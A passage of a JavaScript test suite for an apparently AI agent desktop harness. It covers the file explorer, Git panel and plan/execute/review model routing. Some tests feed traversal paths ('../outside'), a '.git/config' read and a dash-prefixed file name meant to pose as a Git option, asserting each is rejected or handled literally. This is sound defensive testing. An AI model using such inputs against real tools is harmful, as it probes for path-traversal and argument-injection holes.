  mkdirSync(second); mkdirSync(outsider);
  const base = join(agent, "pi-desktop-workspaces", `project${workspaceSuffix(cwd)}`);
  mkdirSync(base, {recursive: true});
  writeFileSync(join(agent, "pi-desktop.json"), JSON.stringify({projects: {
    [cwd]: {}, [second]: {parent: cwd}, [outsider]: {},
  }}));
  for (const [name, target] of [["main",cwd],["extra",second],["not-member",outsider]]) {
    symlinkSync(target, join(base, name), process.platform === "win32" ? "junction" : "dir");
    execFileSync("git", ["init", "-q"], {cwd: target});
    writeFileSync(join(target, "note"), name);
  }
  ctx.cwd = base;
  const run = (action, input = "") => workspacePanel(pi, ctx, {git:true, files:true}, action, input, en=>en);
  assert.deepEqual((await run("files")).rows.map(r=>r.value).sort(), ["extra", "main"]);
  await run("git:select", "extra");
  await assert.rejects(run("git:select", "not-member"));
  await run("git:stage", "note");
  const staged = cwd => execFileSync("git", ["diff", "--cached", "--name-only"], {cwd, encoding: "utf8"}).trim();
  assert.equal(staged(second), "note");
  assert.equal(staged(cwd), "");
  assert.equal(staged(outsider), "");
});

test("file tree preserves expansion, creates in the selected folder and keeps layout", async t => {
  const {cwd,ctx,pi}=harness(t);
  mkdirSync(join(cwd,"src"));
  writeFileSync(join(cwd,"src","app.ts"),"export {}");
  const view=explorer(pi,{files:true});
  const panel=(action,input="")=>view(ctx, action,input,en=>en);
  assert.deepEqual((await panel("files")).rows.map(r=>r.label), ["src"]);
  const expanded=await panel("files:expand","src");
  assert.equal(expanded.rows[1].depth,1);
  assert.equal(expanded.actions[0].value,"src");
  ctx.ui.input=async()=>"new.ts";
  await panel("files:new","src");
  const preview=await panel("files:select","src/app.ts");
  assert.match(preview.text,/export/);
  assert.ok(!preview.actions.some(a=>a.action==="files:new"||a.action==="files:mkdir"));
  assert.equal((await panel("files:open","src/app.ts")).text,join(cwd,"src","app.ts"));
  assert.equal((await panel("files")).rows.length,3);
  assert.equal((await panel("files:expand","src")).rows.length,1);
  await assert.rejects(panel("files:open","../outside"));
  ctx.isProjectTrusted=()=>false;
  await assert.rejects(panel("files"));
});

test("file manager rename, copy, cut, paste and delete stay inside the workspace", async t => {
  const {cwd,ctx,pi}=harness(t);
  mkdirSync(join(cwd,"src")); mkdirSync(join(cwd,"dst"));
  writeFileSync(join(cwd,"src","a.ts"),"alpha");
  const view=explorer(pi,{files:true});
  const panel=(action,input="")=>view(ctx,action,input,en=>en);
  await panel("files:copy","src/a.ts");
  await panel("files:paste","dst");
  assert.equal(readFileSync(join(cwd,"dst","a.ts"),"utf8"),"alpha");
  await panel("files:cut","src/a.ts");
  await panel("files:paste","dst");
  assert.ok(!existsSync(join(cwd,"src","a.ts")));
  assert.equal(readFileSync(join(cwd,"dst","a.ts"),"utf8"),"alpha");
  ctx.ui.input=async()=>"renamed.ts";
  await panel("files:rename","dst/a.ts");
  assert.ok(existsSync(join(cwd,"dst","renamed.ts")));
  ctx.ui.confirm=async()=>true;
  await panel("files:delete","dst/renamed.ts");
  assert.ok(!existsSync(join(cwd,"dst","renamed.ts")));
  await assert.rejects(panel("files:copy","../outside"));
  ctx.ui.confirm=async()=>false;
  writeFileSync(join(cwd,"dst","keep.ts"),"keep");
  await assert.rejects(panel("files:delete","dst/keep.ts"));
  assert.ok(existsSync(join(cwd,"dst","keep.ts")));
});

test("Git panel stages, commits, discards tracked and untracked files", async t => {
  const {cwd,ctx,pi}=harness(t);
  const run=(action,input="")=>workspacePanel(pi,ctx,{git:true,files:true},action,input,en=>en);
  execFileSync("git",["init","-q"],{cwd});
  execFileSync("git",["config","user.email","test@example.invalid"],{cwd});
  execFileSync("git",["config","user.name","Test"],{cwd});
  execFileSync("git",["config","commit.gpgsign","false"],{cwd});
  writeFileSync(join(cwd,"a.txt"),"one");
  await run("git:stage","a.txt");
  await run("git:commit","initial commit");
  assert.match(execFileSync("git",["log","-1","--pretty=%s"],{cwd,encoding:"utf8"}),/initial commit/);
  writeFileSync(join(cwd,"a.txt"),"two");
  ctx.ui.confirm=async()=>false;
  await assert.rejects(run("git:discard","a.txt"),/Cancelled/);
  assert.equal(readFileSync(join(cwd,"a.txt"),"utf8"),"two");
  await assert.rejects(run("git:discard-all"),/Cancelled/);
  assert.equal(readFileSync(join(cwd,"a.txt"),"utf8"),"two");
  ctx.ui.confirm=async()=>true;
  await run("git:discard","a.txt");
  assert.equal(readFileSync(join(cwd,"a.txt"),"utf8"),"one");
  writeFileSync(join(cwd,"new.txt"),"untracked");
  await run("git:discard","new.txt");
  assert.ok(!existsSync(join(cwd,"new.txt")));
  writeFileSync(join(cwd,"b.txt"),"b");
  await run("git:stage-all");
  assert.match(execFileSync("git",["diff","--cached","--name-only"],{cwd,encoding:"utf8"}),/b.txt/);
  await run("git:unstage-all");
  writeFileSync(join(cwd,"a.txt"),"three");
  await run("git:stage","a.txt");
  ctx.ui.confirm=async()=>false;
  await assert.rejects(run("git:commit","cancelled"),/Cancelled/);
  assert.match(execFileSync("git",["log","-1","--pretty=%s"],{cwd,encoding:"utf8"}),/initial commit/);
  ctx.ui.confirm=async()=>true;
  await assert.rejects(run("git:commit",""), /commit message/i);
});

test("Git panel exposes branch state, grouped changes, timeline and commit details", async t => {
  const {cwd,ctx,pi}=harness(t);
  const run=(action,input="")=>workspacePanel(pi,ctx,{git:true,files:true},action,input,en=>en);
  execFileSync("git",["init","-q"],{cwd});
  execFileSync("git",["config","user.email","test@example.invalid"],{cwd});
  execFileSync("git",["config","user.name","Test"],{cwd});
  execFileSync("git",["config","commit.gpgsign","false"],{cwd});
  const empty=await run("git");
  assert.ok(empty.git.branch);
  assert.equal(empty.git.repo,"project");
  assert.equal(empty.git.staged,0);
  assert.equal(empty.git.changes,0);
  assert.deepEqual(empty.git.commits,[]);
  writeFileSync(join(cwd,"a.txt"),"one");
  await run("git:stage","a.txt");
  const staged=await run("git");
  assert.equal(staged.git.staged,1);
  assert.equal(staged.git.changes,0);
  assert.equal(staged.rows.find(row=>row.value==="a.txt").detail,"A");
  assert.equal(staged.rows.find(row=>row.action==="group").detail,"1");
  await run("git:commit","initial commit");
  execFileSync("git",["branch","feature"],{cwd});
  execFileSync("git",["-c","tag.gpgSign=false","tag","v1"],{cwd});
  execFileSync("git",["update-ref","refs/remotes/origin/main","HEAD"],{cwd});
  writeFileSync(join(cwd,"a.txt"),"two");
  writeFileSync(join(cwd,"new.txt"),"untracked");
  const changed=await run("git");
  assert.equal(changed.git.staged,0);
  assert.equal(changed.git.changes,2);
  assert.equal(changed.rows.find(row=>row.value==="a.txt").detail,"M");
  assert.equal(changed.rows.find(row=>row.value==="new.txt").detail,"U");
  assert.match(changed.rows.find(row=>row.action==="group").label,/Changes/);
  const [commit]=changed.git.commits;
  assert.equal(commit.subject,"initial commit");
  assert.ok(commit.hash && commit.short && commit.author && commit.date);
  const refs=Object.fromEntries(commit.refs.map(ref=>[ref.label,ref.kind]));
  assert.equal(refs[changed.git.branch],"head");
  assert.equal(refs.feature,"local");
  assert.equal(refs["origin/main"],"remote");
  assert.equal(refs.v1,"tag");
  const detail=await run("git:commit-view",commit.hash);
  assert.equal(detail.actions[0].action,"git:back-diff");
  assert.ok(detail.rows.some(row=>row.label.includes("+one")));
  await assert.rejects(run("git:commit-view","not-a-hash"));
  assert.equal((await run("git:back-diff")).git.branch,changed.git.branch);
});

test("workspace previews, exclusive create and literal Git paths, no automatic execution", async t => {
  const {ctx, pi, cwd} = harness(t);
  const run = (action, input = "") => workspacePanel(pi, ctx, {git:true,files:true,terminal:true},action,input,en=>en);
  const file = "-name [literal].txt";
  ctx.ui.input = async () => file;
  await run("files:new");
  assert.ok(existsSync(join(cwd,file)));
  writeFileSync(join(cwd,file), "kept");
  await assert.rejects(run("files:new"));
  assert.match((await run("files:select",file)).text, /kept/);
  await assert.rejects(run("files:select",".git/config"));
  await assert.rejects(run("files","../project"));
  execFileSync("git", ["init","-q"], {cwd});
  assert.ok((await run("git")).rows.some(row => row.value === file));
  await run("git:stage",file);
  assert.equal(execFileSync("git",["diff","--cached","--name-only"],{cwd,encoding:"utf8"}).trim(),file);
  await run("git:unstage",file);
  assert.equal(execFileSync("git",["diff","--cached","--name-only"],{cwd,encoding:"utf8"}), "");
  assert.equal(readFileSync(join(cwd, file), "utf8"), "kept");
  ctx.ui.confirm = async () => false;
  await assert.rejects(run("terminal", "echo hi"));
  ctx.isProjectTrusted = () => false;
  await assert.rejects(run("git"),/trust/);
});

test("adaptive delegation, side context, title and adaptive-pi runtime", async t => {
  const {ctx, pi, events, append, entries, tools, dir} = harness(t);
  const models = ["main", "helper"].map(id => ({id, provider:"fixture",api:"openai",contextWindow:8192,maxTokens:4096,cost:{input:1,output:1}}));
  const inputs = [];
  ctx.model = models[0]; ctx.scopedModels = [];
  ctx.modelRegistry = {getAvailable: () => models, complete: async (model, prompt, opts) => {
    inputs.push([model.id, prompt, opts]);
    return { provider:model.provider, model:model.id, usage:{input:1,output:2,totalTokens:3}, content:[{type:"text", text:"Title"}],stopReason:"stop" };
  }};
  const opts = parseHarness({models:{mode:"adaptive", maxCalls:1, title:true, side:true, roles:{executor:"fixture/helper", review:"fixture/helper", title:"fixture/helper"}}}).models;
  opts.adaptive.maxRequests = 1;
  const run = installModels(pi, opts, { adaptiveBaseDir: join(dir, "adaptive-data") });
  assert.ok(tools.get_resources && tools.consult_model && tools.spawn_agent && tools.handoff && tools.memory_search);
  assert.equal(tools.subagent, undefined);
  assert.equal(tools.harness_consult, undefined);
  await events.before_agent_start({ prompt: "hello" }, ctx);
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(pi.getSessionName(), "Title");
  append({type:"message", message:{role:"user",content:"hello"}});
  const longReply = "START-" + "x".repeat(3000) + "-END";
  append({type:"message", message:{role:"assistant",stopReason:"stop",content:[{type:"text",text:longReply},{type:"thinking",thinking:"hidden"}]}});
  const resources = JSON.parse((await tools.get_resources.execute("r",{},undefined,undefined,ctx)).content[0].text);
  assert.equal(resources.budget.defaultTimeoutMs, 120000);
  assert.equal(resources.budget.maxTimeoutMs, 600000);
  const consult = () => tools.consult_model.execute("x",{resourceId:"fixture/helper",prompt:"patch"},undefined,undefined,ctx);
  const res = JSON.parse((await consult()).content[0].text);
  assert.equal(res.resourceId, "fixture/helper");
  assert.equal(res.usage.rawUsage, undefined);
  await assert.rejects(consult(), /budget/i);
  await run(ctx,"side","clarify");
  await events.agent_settled({},ctx);
  assert.equal(pi.getSessionName(), "Title");
  assert.doesNotMatch(JSON.stringify(inputs),/hidden/);
  assert.equal(entries.filter(e=>e.type==="message").length, 2);
  await run(ctx,"side","next");
  assert.match(JSON.stringify(inputs.at(-1)),/clarify/);
  assert.match(JSON.stringify(inputs.at(-1)),/START-.*-END/);
  assert.equal(JSON.parse(await run(ctx,"transcript","")).length,2);
  events.session_tree();
  assert.deepEqual(JSON.parse(await run(ctx,"transcript","")),[]);
  events.session_shutdown();
});

test("fixed modes allow silent switches, replanning and iterative review", async t => {
  const {ctx, pi, events, tools, virtual} = harness(t);
  const models = ["plan", "exec", "review"].map((id, i) => ({
    id, name: id, provider:"fixture", api:"openai", contextWindow:8192, maxTokens:4096,
    reasoning: i < 2, thinkingLevelMap: i === 1 ? {minimal:null, xhigh:null} : undefined,
    cost:{input:1,output:1},
  }));
  ctx.scopedModels = [];
  ctx.modelRegistry = {getAvailable: () => models, find: (p,id) => models.find(m => m.provider===p && m.id===id)};
  const tracker = new TelemetryTracker();
  const levels = ["off", "minimal", "low", "medium", "high", "xhigh", "max"];
  const supported = model => !model.reasoning ? ["off"] : levels.filter(level => model.thinkingLevelMap?.[level] !== null && ((level !== "xhigh" && level !== "max") || model.thinkingLevelMap?.[level] !== undefined));
  const clampThinkingLevel = (model, requested) => {
    const available = supported(model);
    if (available.includes(requested)) return requested;
    const i = levels.indexOf(requested);
    return [...levels.slice(i), ...levels.slice(0, i).reverse()].find(level => available.includes(level)) ?? "off";
  };
  const run = installModels(pi, parseHarness({models:{mode:"roles", efforts:{plan:"medium", executor:"xhigh"}, roles:{plan:"fixture/plan", executor:"fixture/exec", review:"fixture/review"}}}).models, {tracker, clampThinkingLevel});
  assert.equal(tools.harness_consult, undefined);
  assert.equal(tools.switch_mode.defaultActive, false);
  const orchestrator = virtual.find(m => m.provider === "pi-harness" && m.id === "orchestrator");
  ctx.model = {...orchestrator, api:"pi-virtual"};
  assert.equal(tracker.snapshot(pi, ctx).orchestration.model, "fixture/plan");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.thinkingLevel, "medium");
  const route = (reason, state, messages=[], extra={}) => orchestrator.route({reason, state, messages, thinkingLevel:"off", ...extra}, ctx);
  let out = route("user", undefined, [{role:"user",content:"do it"}]);
  assert.equal(out.model.id, "plan"); assert.equal(out.state.phase, "plan");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.role, "plan");
  const prompt = {systemPromptOptions:{selectedTools:["read","edit"], sections:{model:"legacy orchestrator"}}};
  events.before_agent_start(prompt, ctx);
  assert.ok(prompt.systemPromptOptions.selectedTools.includes("switch_mode"));
  assert.match(prompt.systemPromptOptions.sections.model, /fixture\/plan.*mode: plan/);
  assert.match(prompt.systemPromptOptions.sections.model, /small, localized, low-risk tasks directly/);
  assert.equal(Object.keys(tools.switch_mode.parameters.properties).join(","), "mode");
  // Small edits stay on the planning model with no automatic model switch.
  out = route("continuation", out.state, [{role:"user"},{role:"assistant"},{role:"toolResult",toolName:"edit",isError:false},{role:"toolResult",toolName:"bash",isError:false}]);
  assert.equal(out.model.id, "plan"); assert.equal(out.state.phase, "plan");
  // A session-only planning effort applies to planning and review, not execution.
  assert.equal(await run(ctx, "effort", "low"), "low");
  // The active continuation keeps its dispatched effort; the next plan preview uses low.
  assert.equal(tracker.snapshot(pi, ctx).orchestration.thinkingLevel, "medium");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.thinkingLevel, "low");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.override, "low");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.defaultThinkingLevel, "medium");
  assert.deepEqual(tracker.snapshot(pi, ctx).orchestration.plan.levels, ["off", "minimal", "low", "medium", "high"]);
  await assert.rejects(run(ctx, "effort", "xhigh"), /not supported/);
  await assert.rejects(run(ctx, "effort", "bogus"), /Expected inherit/);
  out = route("user", undefined, [{role:"user",content:"do it"}]);
  assert.equal(out.thinkingLevel, "low");
  // The routed prompt replaces the stale section on every continuation without
  // editing historical messages or changing a physical model's tools.
  const system = {role:"system", content:"base", sections:{model:"old"}};
  events.context_with_system({messages:[system,{role:"user",content:"do it"}]}, ctx);
  assert.match(system.sections.model, /fixture\/plan/);
  assert.equal(system.content, "base");

  const transfer = async mode => tools.switch_mode.execute("h", {mode}, undefined, undefined, ctx);
  assert.match(system.sections.model, /plan alone is not completion/);
  assert.match(system.sections.model, /success is verifiable/);
  assert.equal(tools.harness_handoff, undefined);
  const originalProjection = ctx.sessionManager.buildSessionProjection;
  const call = {type:"toolCall", id:"h", name:"switch_mode", arguments:{mode:"execute"}};
  ctx.sessionManager.buildSessionProjection = () => ({messages:[{role:"assistant", content:[call]}], entries:[]});
  await assert.rejects(transfer("review"), /Invalid switch/);
  assert.deepEqual((await transfer("execute")).details, {from:"plan", to:"executor"});
  // A handoff is refused when the target model could not fit the current
  // assistant message even after compaction.
  ctx.sessionManager.buildSessionProjection = () => ({messages:[
    {role:"assistant", content:[{type:"text", text:"x".repeat(50000)}, call], stopReason:"toolUse"}
  ], entries:[]});
  await assert.rejects(transfer("execute"), /Mode switch blocked: fixture\/exec context window/);
  // Default reserveTokens exceeds an 8K/16K model window, but short projections
  // still fit the model and must not be rejected.
  const shortMessages = [
    {role:"user", content:"Implement the agreed migration plan"},
    {role:"assistant", content:[{type:"text", text:"Use the approved staged migration and rollback checks."}, call]},
  ];
  ctx.sessionManager.buildSessionProjection = () => ({
    messages: shortMessages,
    entries: shortMessages.map(message => ({sourceEntry:{type:"message"}, messages:[message]})),
  });
  await transfer("execute");
  // Per-model compaction overrides are honored even when global settings would not fit.
  const compactionMessages = [
    {role:"user", content:"task"},
    {role:"assistant", content:[{type:"toolCall", id:"r", name:"read", arguments:{path:"huge"}}]},
    {role:"toolResult", content:[{type:"text", text:"x".repeat(40000)}]},
    {role:"assistant", content:[{type:"text", text:"Apply the migration and verify rollback."}, call]},
  ];
  ctx.sessionManager.buildSessionProjection = () => ({
    messages: compactionMessages,
    entries: compactionMessages.map(message => ({sourceEntry:{type:"message"}, messages:[message]})),
  });
  pi.getSettings = () => ({compaction:{reserveTokens:16384, keepRecentTokens:20000, modelOverrides:{
    "fixture/exec":{reserveTokens:1000, keepRecentTokens:500},
  }}});
  // Pi reads compaction settings for the selected virtual model, so an
  // override on the physical target must not make the guard allow the handoff.
  await assert.rejects(transfer("execute"), /Mode switch blocked: fixture\/exec context window/);
  pi.getSettings = () => ({compaction:{reserveTokens:16384, keepRecentTokens:20000, modelOverrides:{
    "pi-harness/orchestrator":{reserveTokens:1000, keepRecentTokens:500},
  }}});
  await transfer("execute");
  // If the retained tail cannot be compacted within the configured budget,
  // refuse instead of sending an oversized request to the smaller model.
  pi.getSettings = () => ({compaction:{reserveTokens:1000, keepRecentTokens:20000}});
  await assert.rejects(transfer("execute"), /Mode switch blocked: fixture\/exec context window/);
  delete pi.getSettings;
  ctx.sessionManager.buildSessionProjection = originalProjection;
  const handed = msg => [{role:"user"},{role:"assistant"},{role:"toolResult",toolName:"harness_handoff",isError:false,details:{from:"plan",to:"executor"}}, ...msg];
  out = route("continuation", out.state, handed([{role:"toolResult",toolName:"write",isError:false}]));
  assert.equal(out.model.id, "exec"); assert.equal(out.state.phase, "executor");
  assert.equal(out.thinkingLevel, "high"); // xhigh is unsupported and clamped down
  assert.equal(tracker.snapshot(pi, ctx).orchestration.thinkingLevel, "high");
  events.context_with_system({messages:[{role:"system", content:"base", sections:{model:"old"}}]}, ctx);
  assert.match(tracker.snapshot(pi, ctx).orchestration.model, /fixture\/exec/);
  // A successful shell or edit result is not a completion signal. Retries keep
  // the failed model, allocation and effort; direct requests use the executor.
  out = route("continuation", out.state, handed([{role:"toolResult",toolName:"edit",isError:false},{role:"toolResult",toolName:"bash",isError:false}]));
  assert.equal(out.state.phase, "executor");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.model, "fixture/exec");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.thinkingLevel, "high");
  const retry = route("retry", out.state, [], {failed:{model:models[2], thinkingLevel:"off", message:{role:"assistant",stopReason:"error"}}});
  assert.equal(retry.model.id, "review"); assert.equal(retry.thinkingLevel, "off");
  assert.equal(route("direct", undefined).model.id, "exec");
  const originalPlanWindow = models[0].contextWindow;
  models[0].contextWindow = 32768;
  assert.equal(route("direct", undefined).model.id, "plan");
  models[0].contextWindow = originalPlanWindow;
  await assert.rejects(transfer("execute"), /Invalid switch from execute/);
  for (const phase of ["executor", "review"]) {
    const state = {...out.state, phase};
    route("continuation", state);
    const {details} = await transfer("plan");
    const replanned = route("continuation", state, [{role:"assistant"},{role:"toolResult",toolName:"switch_mode",details}]);
    assert.equal(replanned.state.phase, "plan");
    assert.equal(replanned.model.id, "plan");
  }
  route("continuation", out.state);
  await transfer("review");
  out = route("continuation", out.state, [{role:"user"},{role:"assistant"},{role:"toolResult",toolName:"harness_handoff",details:{from:"executor",to:"review"}}]);
  assert.equal(out.model.id, "plan"); assert.equal(out.state.phase, "review"); assert.equal(out.thinkingLevel, "low");
  const reviewSystem = {role:"system", content:"base", sections:{model:"old"}};
  events.context_with_system({messages:[reviewSystem]}, ctx);
  assert.match(reviewSystem.sections.model, /fixture\/plan\. Current mode: review\. Thinking effort: low/);
  // Review may send the work back for multiple improvement rounds; no hard
  // revision limit or inherited flag remains in branch state.
  for (let round = 0; round < 3; round++) {
    await transfer("execute");
    out = route("continuation", out.state, [{role:"user"},{role:"assistant"},{role:"toolResult",toolName:"harness_handoff",details:{from:"review",to:"executor"}}]);
    assert.equal(out.model.id, "exec"); assert.equal(out.state.phase, "executor");
    assert.equal(out.state.revision, undefined);
    assert.equal(out.thinkingLevel, "high");
    await transfer("review");
    out = route("continuation", out.state, [{role:"user"},{role:"assistant"},{role:"toolResult",toolName:"harness_handoff",details:{from:"executor",to:"review"}}]);
    assert.equal(out.model.id, "plan"); assert.equal(out.state.phase, "review"); assert.equal(out.thinkingLevel, "low");
    const reviewSystem = {role:"system", content:"base", sections:{model:"old"}};
    events.context_with_system({messages:[reviewSystem]}, ctx);
    assert.match(reviewSystem.sections.model, /Current mode: review/);
    assert.match(reviewSystem.sections.model, /Avoid repeating the same issue without new evidence or progress/);
    assert.doesNotMatch(reviewSystem.sections.model, /final review pass|no further handoff/);
  }
  // A stale plan→review handoff from older branches is not a valid transition.
  const staleReview = route("continuation", {phase:"plan", plan:"fixture/plan", executor:"fixture/exec"},
    [{role:"assistant"},{role:"toolResult",toolName:"harness_handoff",details:{from:"plan",to:"review"}}]);
  assert.equal(staleReview.state.phase, "plan");
  // Interrupted user turns resume the last role; a completed turn starts fresh.
  out = route("continuation", out.state, [{role:"user"},{role:"assistant"},{role:"toolResult",toolName:"harness_handoff",details:{from:"review",to:"executor"}}]);
  const resumed = route("user", out.state, [
    {role:"assistant", stopReason:"aborted"}, {role:"user", content:"continue"},
  ]);
  assert.equal(resumed.model.id, "exec"); assert.equal(resumed.state.phase, "executor");
  const toolResumed = route("user", out.state, [
    {role:"assistant", stopReason:"toolUse"}, {role:"user", content:"继续"},
  ]);
  assert.equal(toolResumed.model.id, "exec"); assert.equal(toolResumed.state.phase, "executor");
  const newTask = route("user", out.state, [
    {role:"assistant", stopReason:"aborted"}, {role:"user", content:"fix another module"},
  ]);
  assert.equal(newTask.model.id, "plan"); assert.equal(newTask.state.phase, "plan");
  const pendingHandoff = route("user", {phase:"plan", plan:"fixture/plan", executor:"fixture/exec"}, [
    {role:"user", content:"implement"},
    {role:"assistant", stopReason:"toolUse"},
    {role:"toolResult", toolName:"harness_handoff", isError:false, details:{from:"plan", to:"executor"}},
    {role:"user", content:"continue"},
  ]);
  assert.equal(pendingHandoff.model.id, "exec");
  assert.equal(pendingHandoff.state.phase, "executor");
  const freshTurn = route("user", out.state, [
    {role:"assistant", stopReason:"stop"}, {role:"user", content:"continue"},
  ]);
  assert.equal(freshTurn.model.id, "plan"); assert.equal(freshTurn.state.phase, "plan");
  // Manually switching to a physical model removes the handoff tool; switching
  // back to Orchestrator starts a fresh planning turn even after an abort.
  let activeTools = ["read", "switch_mode"];
  pi.getActiveTools = () => activeTools;
  pi.setActiveTools = names => { activeTools = names; };
  assert.equal(await run(ctx, "effort", "high"), "high");
  events.model_select({model: models[1], previousModel: orchestrator}, ctx);
  assert.deepEqual(activeTools, ["read"]);
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.override, undefined);
  events.model_select({model: orchestrator, previousModel: models[1]}, ctx);
  assert.deepEqual(activeTools, ["read", "switch_mode"]);
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.override, undefined);
  out = route("user", out.state, [
    {role:"assistant", stopReason:"aborted"}, {role:"user", content:"continue"},
  ]);
  assert.equal(out.model.id, "plan"); assert.equal(out.state.phase, "plan");
  // Reset restores the configured effort; a new session also clears the override.
  assert.equal(await run(ctx, "effort", "inherit"), "inherit");
  out = route("user", undefined, [{role:"user",content:"again"}]);
  assert.equal(out.thinkingLevel, "medium");
  await run(ctx, "effort", "high");
  events.session_start({}, ctx);
  assert.equal(tracker.snapshot(pi, ctx).orchestration.thinkingLevel, "medium");
  // Changing effort during an active request updates the next-plan preview
  // without dropping the in-flight role or breaking its handoff.
  out = route("user", undefined, [{role:"user",content:"active"}]);
  assert.equal(out.thinkingLevel, "medium");
  assert.equal(await run(ctx, "effort", "low"), "low");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.role, "plan");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.thinkingLevel, "medium");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.thinkingLevel, "low");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.defaultThinkingLevel, "medium");
  // Routing always returns the real physical model parameters; the compaction
  // hook decides whether raw-branch threshold estimates apply.
  const rawRoute = route("user", undefined, [
    {role:"user", content:"task"},
    {role:"assistant", stopReason:"toolUse", content:[
      {type:"text", text:"delegate"},
      {type:"toolCall", id:"h1", name:"harness_handoff", arguments:{to:"executor"}},
    ]},
    {role:"toolResult", toolCallId:"h1", toolName:"harness_handoff", isError:false, details:{from:"plan", to:"executor"}, content:[{type:"text", text:"Continue as executor."}]},
    {role:"assistant", stopReason:"toolUse", content:[
      {type:"text", text:"working"},
      {type:"toolCall", id:"r1", name:"read", arguments:{path:"huge.txt"}},
    ]},
    {role:"toolResult", toolCallId:"r1", toolName:"read", isError:false, content:[{type:"text", text:"x".repeat(200000)}]},
  ]);
  assert.equal(rawRoute.model.id, "plan");
  assert.equal(rawRoute.model.contextWindow, models[0].contextWindow);
  assert.equal(rawRoute.model.maxTokens, models[0].maxTokens);
  // Raw executor output is excluded from the planning projection; planning's
  // own history is not clipped, so Pi's real window still governs its threshold.
  const ownOverflow = route("user", undefined, [
    {role:"user", content:"task"},
    {role:"assistant", stopReason:"toolUse", content:[{type:"text", text:"x".repeat(200000)}]},
  ]);
  assert.equal(ownOverflow.model.contextWindow, models[0].contextWindow);
  assert.equal(ownOverflow.model.maxTokens, models[0].maxTokens);
  events.session_start({}, ctx);
  // A configured model disabled at runtime fails loudly rather than silently switching.
  models.shift();
  assert.throws(() => route("user", undefined, []), /unavailable or disabled: fixture\/plan/);
  ctx.model = models[0];
  const physicalPrompt = {systemPromptOptions:{selectedTools:["read","switch_mode"], sections:{model:"unchanged"}}};
  events.before_agent_start(physicalPrompt, ctx);
  assert.deepEqual(physicalPrompt.systemPromptOptions.selectedTools, ["read"]);
  assert.equal(physicalPrompt.systemPromptOptions.sections.model, "unchanged");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.model, "fixture/plan");
  assert.equal(tracker.snapshot(pi, ctx).orchestration.plan.unavailable, true);
});

test("planning threshold compaction uses effective projection without double-counting provider usage", async t => {
  const {ctx, pi, events, virtual} = harness(t);
  const models = [
    {id:"plan", provider:"fixture", api:"openai", contextWindow:8192, maxTokens:4096},
    {id:"exec", provider:"fixture", api:"openai", contextWindow:200000, maxTokens:4096},
  ];
  ctx.scopedModels = [];
  ctx.modelRegistry = {getAvailable: () => models};
  installModels(pi, parseHarness({models:{mode:"roles",roles:{plan:"fixture/plan",executor:"fixture/exec"}}}).models);
  const orchestrator = virtual.find(m => m.provider === "pi-harness" && m.id === "orchestrator");
  ctx.model = {...orchestrator, api:"pi-virtual"};
  pi.getSettings = () => ({compaction:{reserveTokens:1000, keepRecentTokens:2000}});
  orchestrator.route({reason:"user", state:undefined, messages:[{role:"user",content:"task"}], thinkingLevel:"off"}, ctx);
  const messages = [
    {role:"system", content:"base"},
    {role:"user", content:"task"},
    {role:"assistant", provider:"fixture", model:"plan", stopReason:"toolUse", content:[
      {type:"toolCall", id:"h", name:"harness_handoff", arguments:{to:"executor"}},
    ]},
    {role:"toolResult", toolCallId:"h", toolName:"harness_handoff", isError:false, details:{from:"plan", to:"executor"}, content:[{type:"text", text:"Continue as executor."}]},
    {role:"assistant", provider:"fixture", model:"exec", stopReason:"toolUse", content:[
      {type:"toolCall", id:"r", name:"read", arguments:{path:"huge.txt"}},
    ]},
    {role:"toolResult", toolCallId:"r", toolName:"read", isError:false, content:[{type:"text", text:"x".repeat(400000)}]},
  ];
  ctx.sessionManager.buildSessionProjection = () => ({messages, entries:[]});
  // Without provider usage, raw executor output must not trigger planning compaction.
  assert.equal(events.session_before_compact({reason:"threshold"}, ctx)?.cancel, true);
  // Positive usage from the executor must not be mistaken for planning usage.
  const executorUsage = messages.map(message => message.role === "assistant" && message.model === "exec"
    ? {...message, usage:{totalTokens:5000}} : message);
  ctx.sessionManager.buildSessionProjection = () => ({messages:executorUsage, entries:[]});
  assert.equal(events.session_before_compact({reason:"threshold"}, ctx)?.cancel, true);
  // Usage from the current planning model already measures the effective
  // request; natural threshold compaction must proceed without subtracting again.
  const withUsage = [...messages, {
    role:"assistant", provider:"fixture", model:"plan", stopReason:"stop",
    usage:{totalTokens:5000}, content:[{type:"text", text:"done"}],
  }];
  ctx.sessionManager.buildSessionProjection = () => ({messages:withUsage, entries:[]});
  assert.equal(events.session_before_compact({reason:"threshold"}, ctx), undefined);
});

test("execution without review closes its index before later turns on the same model", () => {
  const result = {role:"toolResult", toolCallId:"r", timestamp:42, toolName:"read", content:"raw"};
  const entries = [{type:"message", id:"one", message:result}];
  const ids = resultIndex(entries);
  assert.deepEqual([...resultIndex([...entries, {...entries[0], id:"two"}]).values()], [""]);
  const projected = projectRoleContext([
    {role:"user", content:"implement"},
    {role:"assistant", content:[{type:"toolCall", name:"switch_mode", id:"m"}]},
    {role:"toolResult", toolName:"switch_mode", toolCallId:"m", details:{from:"plan", to:"executor"}},
    {role:"assistant", content:[{type:"toolCall", name:"read", id:"r", arguments:{path:"file"}}]},
    result,
    {role:"assistant", stopReason:"stop", content:"done"},
    {role:"user", content:"next task"},
    {role:"assistant", stopReason:"stop", content:"next answer"},
    {role:"user", content:"another task"},
  ], {role:"plan", resultIds:ids, planKey:"fixture/a", executorKey:"fixture/a"});
  assert.match(projected[3].content[0].text, /read: file \[result:one\]/);
  assert.equal(projected[4].content, "next task");
  assert.equal(projected[5].content, "next answer");
});

test("role projection keeps valid planning context and preserves executor history", t => {
  const huge = "HUGE_OUTPUT_".repeat(3000) + "HUGE_TAIL";
  const messages = [
    {role:"system", content:"base", sections:{model:"old"}},
    {role:"user", content:"fix the bug"},
